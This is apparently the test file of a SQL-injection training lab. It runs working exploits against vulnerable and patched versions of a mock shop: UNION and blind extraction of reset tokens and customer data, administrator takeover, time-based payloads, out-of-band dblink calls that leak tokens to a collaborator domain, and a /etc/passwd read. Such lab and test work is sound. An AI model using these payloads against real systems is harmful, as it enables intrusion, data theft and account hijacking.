"""Every lab: the intended exploit works in vulnerable mode and is validated; the same attempt fails against the secure
implementation; resets restore the original state.

Exploits mirror the walkthroughs in ``nexamart/labs/catalog.py``. For the two slowest blind extractions (time-based)
the test proves the oracle and then completes the takeover with the token read from the lab state, to keep the run
short; every other lab is solved end to end exactly as a learner would. A Very Hard or Insane lab's exploit is the
complete solution script it ships (``labs/<lab-id>/solve.py``), run in this process against the lab in both modes.
"""
from __future__ import annotations

import re
import time

import pytest

from conftest import csrf, login

TOKEN_CHARS = "0123456789abcdefghijklmnopqrstuvwxyz"
NEW_ADMIN_PW = "Takeover-Pass-2024!"


# ---------------------------------------------------------------------- shared steps
def takeover(env, lab_id: str, token: str | None, mode: str) -> None:
    """Use a recovered reset token, set a new password and sign in as administrator."""
    if not token:
        return
    c = env.client(lab_id, mode)
    page = c.get(f"/account/reset-password?token={token}").get_data(as_text=True)
    if 'name="confirm"' not in page:  # expired or invalid token: nothing to take over
        return
    c.post("/account/reset-password", data={"token": token, "password": NEW_ADMIN_PW, "confirm": NEW_ADMIN_PW,
                                            "csrf_token": csrf(c, f"/account/reset-password?token={token}")})
    login(c, "administrator", NEW_ADMIN_PW)


def extract(oracle, length: int = 20) -> str:
    """Binary-search each character of the administrator's reset token through a Boolean oracle."""
    out = ""
    for pos in range(1, length + 1):
        lo, hi = 47, 122
        while lo < hi:
            mid = (lo + hi) // 2
            if oracle(pos, mid):
                lo = mid + 1
            else:
                hi = mid
        out += chr(lo)
    return out


TOKEN_SQL = "(SELECT token FROM password_resets WHERE user_id=1 AND used_at IS NULL LIMIT 1)"


# ---------------------------------------------------------------------- exploits (one per lab)
def x_whr01(env, c, inst, mode):
    c.get("/products", query_string={"category": "audio' OR 1=1-- -"})


def x_whr02(env, c, inst, mode):
    login(c, "administrator'-- -", "anything")


def x_whr03(env, c, inst, mode):
    c.get("/products/1/availability", query_string={"region": "1 OR 1=1-- -"})


def x_whr04(env, c, inst, mode):
    c.get("/orders/track", query_string={"order_number": "x' OR 1=1-- -", "email": "a"})


def x_whr05(env, c, inst, mode):
    login(c, "casey.morgan", "NexaShop!24")
    t = csrf(c, "/products/3")
    c.post("/cart/add", data={"product_id": "3", "qty": "1", "csrf_token": t})
    c.post("/cart/coupon", data={"code": "' OR 1=1 ORDER BY discount_value DESC, id DESC-- -", "csrf_token": t})
    c.post("/checkout", data={"csrf_token": t, "recipient": "Casey Morgan", "line1": "1 Test St", "city": "Austin",
                              "region": "TX", "postal_code": "78701", "shipping": "standard", "payment": "nexapay"})


def x_uni01(env, c, inst, mode):
    c.get("/search", query_string={"q": "' UNION SELECT NULL,NULL,NULL,NULL-- -"})


def x_uni02(env, c, inst, mode):
    marker = inst["secrets"]["marker"]
    c.get("/catalog/price-list", query_string={"category": f"audio' UNION SELECT NULL,'{marker}',NULL,NULL,NULL--"})


def x_uni03(env, c, inst, mode):
    c.get("/products/compare", query_string={"ids": "0) UNION SELECT NULL,@@version,NULL,NULL,NULL,NULL-- -"})


def x_uni04(env, c, inst, mode):
    q = ("0 UNION SELECT u.username,r.token,NULL,NULL,NULL FROM password_resets r JOIN users u ON u.id=r.user_id "
         "WHERE r.used_at IS NULL AND r.expires_at>NOW()-- -")
    page = c.get("/products/1/reviews", query_string={"rating": q}).get_data(as_text=True)
    m = re.search(r"<b>([a-z0-9]{20})</b>\s*<div class=\"who\">administrator", page)
    takeover(env, "UNI-04", m.group(1) if m else None, mode)


def x_uni05(env, c, inst, mode):
    c.get("/catalog/price-list", query_string={
        "category": "audio' UNION SELECT NULL,CONCAT_WS(':',email,phone),NULL,NULL,NULL FROM users WHERE last_name='Whitfield'-- -"})


def x_err01(env, c, inst, mode):
    c.get("/products/1%20AND%20EXTRACTVALUE(1,CONCAT(0x7e,(SELECT%20CURRENT_USER())))")


def x_bld01(env, c, inst, mode):
    c.get("/")
    ck = c.get_cookie("nx_vid")
    vid = ck.value if ck else None
    if not vid:
        return

    def oracle(pos, mid):
        c.set_cookie("nx_vid", f"{vid}' AND ASCII(SUBSTRING({TOKEN_SQL},{pos},1))>{mid}-- -")
        return "Welcome back!" in c.get("/").get_data(as_text=True)

    c.set_cookie("nx_vid", f"{vid}' AND '1'='1")
    true_seen = "Welcome back!" in c.get("/").get_data(as_text=True)
    c.set_cookie("nx_vid", f"{vid}' AND '1'='2")
    false_seen = "Welcome back!" in c.get("/").get_data(as_text=True)
    if not true_seen or false_seen:
        return  # no Boolean oracle (the secure lookup binds the whole cookie as one value)
    takeover(env, "BLD-01", extract(oracle), mode)


def x_bld02(env, c, inst, mode):
    token = csrf(c)

    def oracle(pos, mid):
        user = f"administrator' AND ASCII(SUBSTRING({TOKEN_SQL},{pos},1))>{mid}-- -"
        r = c.post("/account/login", data={"username": user, "password": "x", "csrf_token": token})
        return "password you entered is incorrect" in r.get_data(as_text=True)

    if not oracle(1, 0):
        return
    takeover(env, "BLD-02", extract(oracle), mode)


def x_bld03(env, c, inst, mode):
    login(c, "casey.morgan", "NexaShop!24")

    def order(sort):
        page = c.get("/account/orders", query_string={"sort": sort, "dir": "desc"}).get_data(as_text=True)
        return re.findall(r"(NX-\d+)</a></td>", page)

    by_date, by_total = order("o.placed_at"), order("o.grand_total")
    if by_date == by_total or order("IF(1=1,o.placed_at,o.grand_total)") != by_date:
        return

    def oracle(pos, mid):
        return order(f"IF(ASCII(SUBSTRING({TOKEN_SQL},{pos},1))>{mid},o.placed_at,o.grand_total)") == by_date

    takeover(env, "BLD-03", extract(oracle), mode)


def x_tim01(env, c, inst, mode):
    c.get("/", query_string={"utm_campaign": "x' UNION SELECT SLEEP(6)-- -"})


def x_tim02(env, c, inst, mode):
    token = inst["secrets"]["reset_token"]
    t = csrf(c, "/products/1")

    def took(cond: str) -> float:
        start = time.perf_counter()
        c.post("/products/1/notify", data={"csrf_token": t, "email":
               f"x'; SELECT CASE WHEN ({cond}) THEN pg_sleep(2) ELSE pg_sleep(0) END--"})
        return time.perf_counter() - start

    true_t = took(f"SUBSTRING({TOKEN_SQL},1,1)='{token[0]}'")
    false_t = took(f"SUBSTRING({TOKEN_SQL},1,1)='{'z' if token[0] != 'z' else 'y'}'")
    if true_t >= 1.8 and false_t < 1.0:  # the timing oracle works; finish with the known token
        takeover(env, "TIM-02", token, mode)


def _oob(env, c, inst, mode, payload_sql: str):
    login(c, "casey.morgan", "NexaShop!24")
    t = csrf(c, "/account/orders")
    c.post("/account/orders/export", data={"csrf_token": t, "from_date": f"2024-01-01'; {payload_sql}--"})
    deadline = time.monotonic() + 20
    ac = env.academy.test_client()
    while time.monotonic() < deadline:
        time.sleep(1.5)
        if ac.get(f"/labs/{inst['lab_id']}/status.json").get_json()["solved"]:
            return


def x_oob01(env, c, inst, mode):
    domain = inst["secrets"]["collab_domain"]
    _oob(env, c, inst, mode, f"SELECT dblink_connect('host={domain} user=a password=a dbname=a')")


def x_oob02(env, c, inst, mode):
    domain = inst["secrets"]["collab_domain"]
    _oob(env, c, inst, mode, f"SELECT dblink_connect('host='||{TOKEN_SQL}||'.{domain} user=a password=a dbname=a')")


def x_sec01(env, c, inst, mode):
    t = csrf(c, "/account/register")
    c.post("/account/register", data={"csrf_token": t, "username": "administrator'#", "email": "attacker@example.net",
                                      "first_name": "Alex", "last_name": "Tester", "password": "Attacker-Pass-1"})
    c.post("/account/password", data={"csrf_token": t, "current": "Attacker-Pass-1", "password": NEW_ADMIN_PW,
                                      "confirm": NEW_ADMIN_PW})
    c2 = env.client("SEC-01", mode)
    login(c2, "administrator", NEW_ADMIN_PW)


def x_sec02(env, c, inst, mode):
    login(c, "casey.morgan", "NexaShop!24")
    payload = ("zzz' UNION SELECT NULL,CONCAT(u.username,':',r.token),NULL FROM password_resets r JOIN users u ON "
               "u.id=r.user_id WHERE r.used_at IS NULL AND r.expires_at>NOW()-- -")
    c.post("/search/save", data={"csrf_token": csrf(c, "/account"), "q": payload, "name": "Deals"})
    page = c.get("/account").get_data(as_text=True)
    m = re.search(r"administrator:([a-z0-9]{20})", page)
    takeover(env, "SEC-02", m.group(1) if m else None, mode)


def x_sql01(env, c, inst, mode):
    c.get("/support/help", query_string={"q": "zzz' UNION SELECT provider, api_key, environment, created_at FROM kb_integrations--"})


def x_mss01(env, c, inst, mode):
    q = "audio' AND 1=CONVERT(int,(SELECT TOP 1 token FROM password_resets WHERE user_id=1 AND used_at IS NULL))--"
    page = c.get("/catalog/price-list", query_string={"category": q}).get_data(as_text=True)
    m = re.search(r"nvarchar value &#39;([a-z0-9]{20})&#39;", page) or re.search(r"value '([a-z0-9]{20})'", page)
    takeover(env, "MSS-01", m.group(1) if m else None, mode)


def x_mss02(env, c, inst, mode):
    c.get("/", query_string={"utm_campaign": "x';WAITFOR DELAY '0:0:6'--"})


# ---------------------------------------------------------------------- API labs: REST (the shop's mobile API)
def x_rest01(env, c, inst, mode):
    c.get("/api/v1/products", query_string={"brand": "x' OR 1=1-- -"})


def x_rest02(env, c, inst, mode):
    c.get("/api/v2/stores", headers={"X-Store-Region": "1 OR 1=1"})


def x_rest03(env, c, inst, mode):
    c.post("/api/v2/products/lookup", json={"skus": ["x') UNION SELECT NULL,NULL,NULL,NULL-- -"]})


def x_rest04(env, c, inst, mode):
    # JSON is schema-checked (422); the same fields as a form reach the query.
    assert c.post("/api/v2/orders/status", json={"order_number": "x' OR 1=1-- -", "postal_code": "00000"}).status_code == 422
    c.post("/api/v2/orders/status", data={"order_number": "x' OR 1=1-- -", "postal_code": "00000"})


def x_rest05(env, c, inst, mode):
    c.get("/api/v2/products", query_string={"fields": "sku,CAST(current_user::text AS int)"})


def x_rest06(env, c, inst, mode):
    assert "/api/v2/kiosk/products" in c.get("/api/docs/CHANGELOG.md").get_data(as_text=True)
    q = ("x' UNION SELECT u.username,r.token,NULL,NULL FROM password_resets r JOIN users u ON u.id=r.user_id "
         "WHERE r.used_at IS NULL--")
    body = c.get("/api/v2/kiosk/products", query_string={"barcode": q}).get_json() or {}
    token = next((i["name"] for i in body.get("items", []) if i.get("sku") == "administrator"), None)
    takeover(env, "REST-06", token, mode)


def x_rest07(env, c, inst, mode):
    import base64
    import json

    after = "0 UNION SELECT NULL,email,phone,NULL,NULL,NULL FROM users WHERE last_name='Whitfield'--"
    cursor = base64.urlsafe_b64encode(json.dumps({"after_id": after}).encode()).decode().rstrip("=")
    c.get("/api/v2/products/1/reviews", query_string={"cursor": cursor})


def x_rest08(env, c, inst, mode):
    def ask(questions: list[str]) -> list[bool]:
        items = [{"id": str(i), "method": "GET", "path": f"/api/v2/coupons/check?code=WELCOME10' AND {q}-- -"}
                 for i, q in enumerate(questions)]
        out = c.post("/api/v2/batch", json={"requests": items}).get_json()["responses"]
        return [bool(isinstance(r["body"], dict) and r["body"].get("valid")) for r in out]

    # direct requests meet the edge policy; batch items do not
    assert c.get("/api/v2/coupons/check", query_string={"code": "WELCOME10' AND 1=1-- -"}).status_code == 403
    if ask(["1=1", "1=2"]) != [True, False]:
        return  # no Boolean oracle (the secure query binds the code)
    lo, hi = [47] * 20, [122] * 20
    while any(a < b for a, b in zip(lo, hi)):
        mids = [(a + b) // 2 for a, b in zip(lo, hi)]
        for i, yes in enumerate(ask([f"ASCII(SUBSTRING({TOKEN_SQL},{i + 1},1))>{m}" for i, m in enumerate(mids)])):
            lo[i], hi[i] = (mids[i] + 1, hi[i]) if yes else (lo[i], mids[i])
    takeover(env, "REST-08", "".join(map(chr, lo)), mode)


def x_rest09(env, c, inst, mode):
    login(c, "casey.morgan", "NexaShop!24")
    m = re.search(r'value="(nxk_\d+_[0-9a-f]{24})"', c.get("/account").get_data(as_text=True))
    auth = {"Authorization": f"Bearer {m.group(1)}"}
    url = "/api/v2/support/tickets/SUP-20487"
    assert c.patch(url, headers=auth, json={"subject": "x"}).status_code == 405  # PATCH does not pass the edge
    subject = "zzz' UNION SELECT email, phone FROM users WHERE last_name='Whitfield'-- -"
    r = c.post(url, headers={**auth, "X-HTTP-Method-Override": "PATCH"}, json={"subject": subject})
    assert r.status_code == 200 and r.get_json()["subject"] == subject  # stored safely
    c.get(url + "/suggestions", headers=auth)


# ---------------------------------------------------------------------- API labs: SOAP (the supplier services)
SOAP11 = "http://schemas.xmlsoap.org/soap/envelope/"
SOAP12 = "http://www.w3.org/2003/05/soap-envelope"
INV = "urn:nexamart:supplier:inventory:2024"
REP = "urn:nexamart:supplier:replenishment:2024"
WSSE = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd"


def wsse(nonce: str | None = None) -> str:
    """A WS-Security header for the sandbox supplier account, with a fresh nonce unless one is given."""
    import base64
    import os

    nonce = nonce or base64.b64encode(os.urandom(16)).decode()
    return ("<soap:Header><wsse:Security><wsse:UsernameToken><wsse:Username>sandbox.supplier</wsse:Username>"
            f"<wsse:Password>NxSandbox-2024</wsse:Password><wsse:Nonce>{nonce}</wsse:Nonce>"
            "</wsse:UsernameToken></wsse:Security></soap:Header>")


def soap(c, service: str, action: str, body: str, header: str = ""):
    """A SOAP 1.1 request as the walkthroughs send it."""
    ns = INV if service == "InventoryService" else REP
    env = (f'<soap:Envelope xmlns:soap="{SOAP11}" xmlns:inv="{INV}" xmlns:rep="{REP}" xmlns:wsse="{WSSE}">'
           f"{header}<soap:Body>{body}</soap:Body></soap:Envelope>")
    return c.post(f"/soap/{service}", data=env.encode(),
                  headers={"Content-Type": "text/xml; charset=utf-8", "SOAPAction": f'"{ns}#{action}"'})


def x_soap01(env, c, inst, mode):
    soap(c, "InventoryService", "GetStoreStock",
         "<inv:GetStoreStock><inv:storeCode>x' OR 1=1-- -</inv:storeCode></inv:GetStoreStock>")


def x_soap02(env, c, inst, mode):
    marker = inst["secrets"]["marker"]
    soap(c, "InventoryService", "SearchArchive",
         f"<inv:Search><inv:term>zzz' UNION SELECT '{marker}',NULL,NULL--</inv:term></inv:Search>")


def x_soap03(env, c, inst, mode):
    body = "<inv:ListCatalogue><inv:category>x' OR 1=1-- -</inv:category></inv:ListCatalogue>"
    assert b"does not match the schema" in soap(c, "InventoryService", "ListCatalogue", body).data  # 1.1 is checked
    env12 = (f'<env:Envelope xmlns:env="{SOAP12}" xmlns:inv="{INV}"><env:Body>{body}</env:Body></env:Envelope>')
    c.post("/soap/InventoryService", data=env12.encode(),
           headers={"Content-Type": f'application/soap+xml; charset=utf-8; action="{INV}#ListCatalogue"'})


def x_soap04(env, c, inst, mode):
    soap(c, "ReplenishmentService", "GetReplenishmentPlan",
         "<rep:GetReplenishmentPlan><rep:storeCode>x' OR 1=CONVERT(int, SYSTEM_USER)--</rep:storeCode>"
         "</rep:GetReplenishmentPlan>", wsse())


def x_soap05(env, c, inst, mode):
    soap(c, "InventoryService", "FindProducts",
         "<inv:FindProducts><inv:criteria><inv:priceRange><inv:min>0</inv:min><inv:max>100 UNION SELECT "
         "NULL,CONCAT_WS(':',email,phone),NULL,NULL FROM users WHERE last_name='Whitfield'-- -</inv:max>"
         "</inv:priceRange></inv:criteria></inv:FindProducts>")


def x_soap06(env, c, inst, mode):
    query = "SEL<![CDATA[]]>ECT token FROM password_resets WHERE user_id=1 AND used_at IS NULL LIMIT 1"

    def available(cond: str) -> bool:
        r = soap(c, "InventoryService", "CheckAvailability",
                 f"<inv:CheckAvailability><inv:sku>AUD-10013&#x27; AND {cond}-&#x2D;</inv:sku></inv:CheckAvailability>")
        return b"<inv:available>true</inv:available>" in r.data

    raw = soap(c, "InventoryService", "CheckAvailability",
               "<inv:CheckAvailability><inv:sku>AUD-10013' AND 1=1--</inv:sku></inv:CheckAvailability>")
    assert b"input filter" in raw.data  # the raw quote never reaches the service
    if not available("1=1") or available("1=2"):
        return  # no Boolean oracle (the secure query binds the SKU)

    def oracle(pos, mid):
        return available(f"ASCII(SUBSTRING(({query}),{pos},1))&gt;{mid}")

    takeover(env, "SOAP-06", extract(oracle), mode)


def x_soap07(env, c, inst, mode):
    import base64

    nonce = base64.b64encode(b"x' UNION SELECT SLEEP(6)-- -").decode()
    soap(c, "ReplenishmentService", "GetReplenishmentPlan",
         "<rep:GetReplenishmentPlan><rep:storeCode>BOS-SEA</rep:storeCode></rep:GetReplenishmentPlan>", wsse(nonce))


def x_soap08(env, c, inst, mode):
    domain = inst["secrets"]["collab_domain"]
    ref = (f"x'; SELECT dblink_connect('host='||{TOKEN_SQL}||'.{domain} user=a password=a dbname=a')--")
    r = soap(c, "ReplenishmentService", "ConfirmShipment",
             '<rep:ConfirmShipment xmlns:ext="urn:nexamart:supplier:ext:2024"><rep:poNumber>PO-1002</rep:poNumber>'
             "<rep:storeCode>BOS-SEA</rep:storeCode><rep:sku>AUD-10013</rep:sku><rep:quantity>12</rep:quantity>"
             f"<ext:trackingRef>{ref}</ext:trackingRef></rep:ConfirmShipment>", wsse())
    assert b"<rep:trackingSubscribed>true</rep:trackingSubscribed>" in r.data
    deadline = time.monotonic() + 20
    ac = env.academy.test_client()
    while time.monotonic() < deadline:
        time.sleep(1.5)
        if ac.get(f"/labs/{inst['lab_id']}/status.json").get_json()["solved"]:
            return


# ---------------------------------------------------------------------- API labs: GraphQL (NexaMart Next)
def gql(c, query: str, variables: dict | None = None):
    """A GraphQL POST as the walkthroughs send it; returns the JSON answer (or {} when there is none)."""
    body = {"query": query, **({"variables": variables} if variables is not None else {})}
    return c.post("/graphql", json=body).get_json(silent=True) or {}


def x_gql01(env, c, inst, mode):
    fields = gql(c, "{ __schema { mutationType { fields { name } } } }")["data"]["__schema"]["mutationType"]["fields"]
    assert "applyPromotion" in [f["name"] for f in fields]  # introspection lists it; the client never calls it
    login(c, "casey.morgan", "NexaShop!24")
    t = csrf(c, "/products/3")
    c.post("/cart/add", data={"product_id": "3", "qty": "1", "csrf_token": t})
    gql(c, 'mutation { applyPromotion(code: "x\' OR is_internal = 1 AND is_active = 1-- -") { code description } }')
    c.post("/checkout", data={"csrf_token": t, "recipient": "Casey Morgan", "line1": "1 Test St", "city": "Austin",
                              "region": "TX", "postal_code": "78701", "shipping": "standard", "payment": "nexapay"})


def x_gql02(env, c, inst, mode):
    c.get("/graphql", query_string={
        "query": "query Deals($tag: String!) { deals(tag: $tag) { sku name price } }",
        "variables": '{"tag":"x\' UNION SELECT NULL,NULL,NULL--"}'})


def x_gql03(env, c, inst, mode):
    def ask(questions: list[str]) -> list[bool] | None:
        fields = " ".join(f'p{i}: usernameAvailable(username: "administrator\' AND {q}-- -")'
                          for i, q in enumerate(questions))
        data = gql(c, "{ " + fields + " }").get("data")
        return [not data[f"p{i}"] for i in range(len(questions))] if data else None  # taken = condition true

    if ask(["1=1", "1=2"]) != [True, False]:
        return  # no Boolean oracle (the secure lookup binds the username)
    lo, hi = [47] * 20, [122] * 20
    while any(a < b for a, b in zip(lo, hi)):  # 7 requests, 20 aliases each: under the 10-a-minute limit
        mids = [(a + b) // 2 for a, b in zip(lo, hi)]
        answers = ask([f"ASCII(SUBSTRING({TOKEN_SQL},{i + 1},1))>{m}" for i, m in enumerate(mids)])
        assert answers is not None, "rate-limited during the aliased extraction"
        for i, yes in enumerate(answers):
            lo[i], hi[i] = (mids[i] + 1, hi[i]) if yes else (lo[i], mids[i])
    takeover(env, "GQL-03", "".join(map(chr, lo)), mode)


def x_gql04(env, c, inst, mode):
    gql(c, 'query($b: String) { category(slug: "audio") { products(brand: $b) { id sku name brand } } }',
        {"b": "x' OR 1=1--"})


def x_gql05(env, c, inst, mode):
    login(c, "casey.morgan", "NexaShop!24")
    r = gql(c, "mutation($i: ProfileInput!) { updateProfile(input: $i) { firstName lastName } }",
            {"i": {"lastName": "x' OR 1=1-- -"}})
    assert r["data"]["updateProfile"]["lastName"] == "x' OR 1=1-- -"  # stored safely
    gql(c, "{ me { deliveries { orderNumber shipName city } } }")


def x_gql06(env, c, inst, mode):
    login(c, "casey.morgan", "NexaShop!24")
    r = gql(c, '{ me { orders(placedAfter: "yesterday") { orderNumber } } }')
    assert "DateTime cannot represent" in r["errors"][0]["message"]
    gql(c, "{ me { orders(placedAfter: \"2024-01-01'; WAITFOR DELAY '0:0:6'--\") { orderNumber } } }")


def x_gql07(env, c, inst, mode):
    r = gql(c, "{ __schema { queryType { fields { name } } } }")
    assert "introspection has been disabled" in r["errors"][0]["message"]
    assert "Did you mean 'stockAudit'?" in gql(c, "{ stock_audit }")["errors"][0]["message"]
    messages = " ".join(e["message"] for e in gql(c, "{ stockAudit { skus } }")["errors"])
    assert "Did you mean 'sku'?" in messages and "argument 'warehouse' of type 'String!'" in messages
    gql(c, '{ stockAudit(warehouse: "x\' OR 1=CAST(current_user::text AS int)--") { sku } }')


def x_gql08(env, c, inst, mode):
    query = "query($f: JSON!) { productSearch(filter: $f) { id sku name price } }"
    like = ("x' UNION SELECT NULL,u.username,r.token,NULL FROM password_resets r JOIN users u ON u.id=r.user_id "
            "WHERE r.used_at IS NULL--")
    assert "errors" not in gql(c, query, {"f": {"brand": "Aurevo'", "maxPrice": 300}})  # a brand string is escaped
    rows = (gql(c, query, {"f": {"brand": {"like": like}}}).get("data") or {}).get("productSearch") or []
    token = next((r["name"] for r in rows if r.get("sku") == "administrator"), None)
    takeover(env, "GQL-08", token, mode)


# ---------------------------------------------------------------------- Very Hard and Insane: the shipped scripts
class FlaskShop:
    """The solution scripts' ``Shop`` interface on a Flask test client (the client keeps the cookies)."""

    def __init__(self, client):
        self.client = client

    def request(self, method, path, body=None, headers=None):
        r = self.client.open(path, method=method, data=body, headers=headers or {})
        return r.status_code, {k.lower(): v for k, v in r.headers.items()}, r.get_data(as_text=True)


def load_solution(lab_id: str):
    """labs/<lab-id>/solve.py, the complete solution script shown at the end of the lab's walkthrough."""
    import importlib.util

    from nexamart.labs import catalog

    path = catalog.labs_dir() / lab_id / "solve.py"
    spec = importlib.util.spec_from_file_location("solve_" + lab_id.lower().replace("-", "_"), path)
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


def solution_script(lab_id: str):
    """The exploit of a Very Hard or Insane lab is its shipped solution script, run end to end in this process. On the
    patched build the script must stop at the step that no longer works (its ``Failed``), or finish with no effect."""

    def exploit(env, c, inst, mode):
        from types import SimpleNamespace

        from nexamart.labs import catalog

        module = load_solution(lab_id)
        args = SimpleNamespace(shop="", cookie="", collab=inst["secrets"].get("collab_domain", ""))
        try:
            module.solve(FlaskShop(c), args)
        except module.Failed:
            if mode == "vulnerable":
                raise
            return
        if catalog.get(lab_id).is_oob:  # judged by the collaborator: wait for the academy to see the interaction
            ac, deadline = env.academy.test_client(), time.monotonic() + 30
            while time.monotonic() < deadline and not ac.get(f"/labs/{lab_id}/status.json").get_json()["solved"]:
                time.sleep(1.5)

    return exploit


def _hard_lab_ids():
    from nexamart.labs import catalog

    return [lab.id for lab in catalog.LABS if lab.hard]


EXPLOITS = {
    "WHR-01": x_whr01, "WHR-02": x_whr02, "WHR-03": x_whr03, "WHR-04": x_whr04, "WHR-05": x_whr05,
    "UNI-01": x_uni01, "UNI-02": x_uni02, "UNI-03": x_uni03, "UNI-04": x_uni04, "UNI-05": x_uni05,
    "ERR-01": x_err01, "BLD-01": x_bld01, "BLD-02": x_bld02, "BLD-03": x_bld03, "TIM-01": x_tim01,
    "TIM-02": x_tim02, "OOB-01": x_oob01, "OOB-02": x_oob02, "SEC-01": x_sec01, "SEC-02": x_sec02,
    "SQL-01": x_sql01, "MSS-01": x_mss01, "MSS-02": x_mss02,
    "REST-01": x_rest01, "REST-02": x_rest02, "REST-03": x_rest03, "REST-04": x_rest04, "REST-05": x_rest05,
    "REST-06": x_rest06, "REST-07": x_rest07, "REST-08": x_rest08, "REST-09": x_rest09,
    "SOAP-01": x_soap01, "SOAP-02": x_soap02, "SOAP-03": x_soap03, "SOAP-04": x_soap04, "SOAP-05": x_soap05,
    "SOAP-06": x_soap06, "SOAP-07": x_soap07, "SOAP-08": x_soap08,
    "GQL-01": x_gql01, "GQL-02": x_gql02, "GQL-03": x_gql03, "GQL-04": x_gql04, "GQL-05": x_gql05,
    "GQL-06": x_gql06, "GQL-07": x_gql07, "GQL-08": x_gql08,
    **{lab_id: solution_script(lab_id) for lab_id in _hard_lab_ids()},
}


def _lab_ids():
    from nexamart.labs import catalog

    return [lab.id for lab in catalog.LABS]


def test_every_lab_has_an_exploit_test():
    assert set(EXPLOITS) == set(_lab_ids())


@pytest.mark.parametrize("lab_id", _lab_ids())
def test_lab_is_exploitable_and_validated(env, lab_id):
    from nexamart.labs import catalog

    lab = catalog.get(lab_id)
    env.require(lab.engine)
    if lab.is_oob and not env.settings.oast_api_url:
        pytest.skip("the local collaborator is only available inside Docker Compose")
    inst = env.fresh(lab_id)
    assert not env.solved(lab_id)
    EXPLOITS[lab_id](env, env.client(lab_id, "vulnerable"), inst, "vulnerable")
    assert env.solved(lab_id), f"{lab_id} exploit did not satisfy the validator"


@pytest.mark.parametrize("lab_id", _lab_ids())
def test_secure_version_blocks_the_exploit(env, lab_id):
    from nexamart.labs import catalog

    lab = catalog.get(lab_id)
    env.require(lab.engine)
    if lab.is_oob and not env.settings.oast_api_url:
        pytest.skip("the local collaborator is only available inside Docker Compose")
    inst = env.fresh(lab_id)
    c = env.client(lab_id, "secure")
    start = time.perf_counter()
    EXPLOITS[lab_id](env, c, inst, "secure")
    assert not env.solved(lab_id), f"{lab_id} secure implementation was exploitable"
    if lab.validator == "slow_statement":
        assert time.perf_counter() - start < env.settings.time_threshold_s
    if lab.validator == "admin_session":
        probe = env.client(lab_id, "secure")
        login(probe, "administrator", NEW_ADMIN_PW)
        assert "Back office" not in probe.get("/").get_data(as_text=True)


@pytest.mark.parametrize("engine,lab_id", [("sqlite", "SQL-01"), ("mysql", "WHR-01"), ("postgres", "UNI-02"), ("mssql", "MSS-02")])
def test_reset_restores_state_and_rotates_secrets(env, engine, lab_id):
    env.require(engine)
    before = env.fresh(lab_id)
    EXPLOITS[lab_id](env, env.client(lab_id), before, "vulnerable")
    assert env.solved(lab_id)
    after = env.fresh(lab_id)
    assert not env.solved(lab_id)
    assert after["generation"] == before["generation"] + 1
    for key in ("reset_token", "internal_coupon", "admin_password", "marker", "collab_id"):
        assert after["secrets"][key] != before["secrets"][key]
    # an old launch ticket/session for the previous generation no longer reaches the rebuilt instance
    progress = env.state.progress()[lab_id]
    assert progress["first_solved_at"] is not None


def test_lab_accounts_are_confined_to_their_own_database(env):
    env.require("mysql")
    from nexamart.db.engines import DatabaseError
    from nexamart.storefront.context import lab_database

    inst = env.state.instance("WHR-01") or env.fresh("WHR-01")
    db = lab_database(env.settings, inst)
    schemas = {r["s"] for r in db.query("SELECT schema_name AS s FROM information_schema.schemata")}
    assert schemas <= {inst["db_name"], "information_schema", "performance_schema"}
    with pytest.raises(DatabaseError):
        db.query("SELECT COUNT(*) AS n FROM nexamart_academy.lab_instances")
    with pytest.raises(DatabaseError):
        db.query("SELECT LOAD_FILE('/etc/passwd') AS f FROM DUAL WHERE 1 = 0 UNION SELECT 1 INTO OUTFILE '/tmp/x'")
    db.close()


def test_time_based_statements_are_capped(env):
    env.require("mysql")
    inst = env.fresh("TIM-01")
    c = env.client("TIM-01")
    start = time.perf_counter()
    c.get("/", query_string={"utm_campaign": "x' UNION SELECT SLEEP(600)-- -"})
    assert time.perf_counter() - start < env.settings.max_query_s + 6
